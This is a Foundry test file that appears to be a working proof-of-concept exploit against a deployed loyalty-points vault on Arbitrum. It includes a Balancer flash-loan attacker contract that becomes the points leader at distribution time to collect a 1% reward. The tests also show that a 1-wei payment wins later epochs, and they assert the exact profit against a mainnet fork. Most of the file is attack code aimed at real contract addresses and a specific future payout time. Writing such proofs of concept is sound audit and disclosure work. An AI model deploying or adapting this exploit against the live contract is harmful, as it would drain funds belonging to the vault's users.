// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IVault {
    function updatePoints(address _trader, uint256 _refID) external payable;
    function loyaltyPointsLeader() external view returns (address);
    function leadingPoints() external view returns (uint256);
    function nextDistributionTime() external view returns (uint256);
    function loyaltyPoints(address) external view returns (uint256);
    function AFFILIATE_NFT() external view returns (address);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IBalancerVault {
    function flashLoan(address recipient, IERC20[] memory tokens, uint256[] memory amounts, bytes memory userData) external;
    function getProtocolFeesCollector() external view returns (address);
}
interface IFeeCollector { function getFlashLoanFeePercentage() external view returns (uint256); }

contract BalancerAttacker {
    address constant VAULT = 0x3cfc3CBA1B4aAF969057F590D23efe46848F4270;
    address constant BAL = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    uint256 public profit;
    receive() external payable {}
    function attack(uint256 amount) external {
        IERC20[] memory tokens = new IERC20[](1); tokens[0] = IERC20(WETH);
        uint256[] memory amounts = new uint256[](1); amounts[0] = amount;
        IBalancerVault(BAL).flashLoan(address(this), tokens, amounts, "");
    }
    function receiveFlashLoan(IERC20[] memory, uint256[] memory amounts, uint256[] memory feeAmounts, bytes memory) external {
        require(msg.sender == BAL, "vault");
        uint256 amt = amounts[0];
        uint256 owed = amt + feeAmounts[0];
        IWETH(WETH).withdraw(amt);
        uint256 pay = IVault(VAULT).leadingPoints() + 1;
        IVault(VAULT).updatePoints{value: pay}(address(this), 0);
        uint256 bal = address(this).balance;
        IWETH(WETH).deposit{value: owed}();
        IERC20(WETH).transfer(BAL, owed);
        profit = bal - owed;
    }
}

contract FreshTopCutTest is Test {
    address constant VAULT = 0x3cfc3CBA1B4aAF969057F590D23efe46848F4270;
    address constant NFT = 0xFbEc13381B63E811538F63177CfD2B5FF925e88b;
    uint256 constant FRESH_PIN = 536381573;
    uint256 constant DUE = 1798344000;
    uint256 constant PAY = 51769997149067; // leadingPoints + 1 at fresh pin
    address constant ATTACKER = address(0xBEEF);
    address constant ATTACKER2 = address(0xB0B);
    address constant BAL = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

    function setUp() public {
        vm.createSelectFork(vm.envOr("ARB_FORK_URL", string("https://arb1.arbitrum.io/rpc")), FRESH_PIN);
        vm.deal(ATTACKER, 1 ether);
        vm.deal(ATTACKER2, 1 ether);
    }

    function test_fresh_state_and_timing() public {
        emit log_named_uint("fresh_block_timestamp", block.timestamp);
        emit log_named_uint("vault_balance", VAULT.balance);
        emit log_named_uint("leadingPoints", IVault(VAULT).leadingPoints());
        emit log_named_uint("nextDistributionTime", IVault(VAULT).nextDistributionTime());
        emit log_named_uint("seconds_to_due", IVault(VAULT).nextDistributionTime() - block.timestamp);
        assertEq(VAULT.balance, 17078916318966944);
        assertEq(IVault(VAULT).leadingPoints(), 51769997149066);
        assertEq(IVault(VAULT).nextDistributionTime(), DUE);
        assertEq(IVault(VAULT).loyaltyPointsLeader(), 0xd156D589f747499d0F2b256F7B93c902F326c005);
        assertEq(IVault(VAULT).AFFILIATE_NFT(), NFT);
        assertEq(address(IVault(NFT)).code.length, 6946);
        assertEq(address(VAULT).code.length, 4542);
        assertLt(block.timestamp, DUE);
        // Balancer live liquidity + fee
        uint256 feePct = IFeeCollector(IBalancerVault(BAL).getProtocolFeesCollector()).getFlashLoanFeePercentage();
        emit log_named_uint("balancer_fee_pct", feePct);
        emit log_named_uint("balancer_vault_weth", IERC20(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1).balanceOf(BAL));
    }

    function test_negative_before_due_and_same_epoch() public {
        uint256 before = VAULT.balance;
        vm.prank(ATTACKER);
        IVault(VAULT).updatePoints{value: PAY}(ATTACKER, 0);
        require(ATTACKER.balance == 1 ether - PAY, "no reward before due");
        require(VAULT.balance == before + PAY, "vault should keep payment");
        require(IVault(VAULT).loyaltyPointsLeader() == ATTACKER, "leader updated but not paid");
        // flashloan path must revert before due because repayment cannot be covered
        BalancerAttacker a = new BalancerAttacker();
        (bool ok,) = address(a).call(abi.encodeWithSignature("attack(uint256)", uint256(1e14)));
        require(!ok, "flashloan attack should revert before due");
        emit log_named_string("pre_due_flashloan", "reverted as expected");
    }

    function test_direct_path_at_due_and_second_epoch() public {
        vm.warp(DUE);
        uint256 balBefore = VAULT.balance;
        uint256 attackerBefore = ATTACKER.balance;
        vm.prank(ATTACKER);
        uint256 g = gasleft();
        IVault(VAULT).updatePoints{value: PAY}(ATTACKER, 0);
        uint256 gasUsed = g - gasleft();
        uint256 net = ATTACKER.balance - attackerBefore;
        uint256 reward = (balBefore + PAY) / 100;
        emit log_named_uint("gas_used_updatePoints", gasUsed);
        emit log_named_uint("vault_balance_before", balBefore);
        emit log_named_uint("payment", PAY);
        emit log_named_uint("reward", reward);
        emit log_named_uint("net_profit_wei", net);
        emit log_named_uint("vault_balance_after", VAULT.balance);
        assertEq(net, 119536866012093);
        assertEq(net, reward - PAY);
        assertEq(VAULT.balance, balBefore + PAY - reward);
        assertEq(IVault(VAULT).leadingPoints(), 0);
        assertEq(IVault(VAULT).loyaltyPointsLeader(), address(0));
        assertEq(IVault(VAULT).nextDistributionTime(), DUE + 604800);
        // second epoch: 1 wei wins 1% of then-current balance
        vm.warp(DUE + 604800);
        uint256 b2 = ATTACKER2.balance;
        vm.prank(ATTACKER2);
        IVault(VAULT).updatePoints{value: 1}(ATTACKER2, 0);
        uint256 net2 = ATTACKER2.balance - b2;
        emit log_named_uint("second_epoch_net_wei", net2);
        assertEq(net2, 169593794529547);
    }

    function test_balancer_flashloan_feasible_at_due() public {
        vm.warp(DUE);
        BalancerAttacker a = new BalancerAttacker();
        a.attack(1e14); // 0.0001 WETH flashloan
        uint256 profit = a.profit();
        emit log_named_uint("flashloan_amount_wei", 1e14);
        emit log_named_uint("flashloan_profit_wei", profit);
        assertEq(profit, 119536866012093);
        assertEq(VAULT.balance, 16959379452954851);
        assertEq(IVault(VAULT).nextDistributionTime(), DUE + 604800);
    }
}
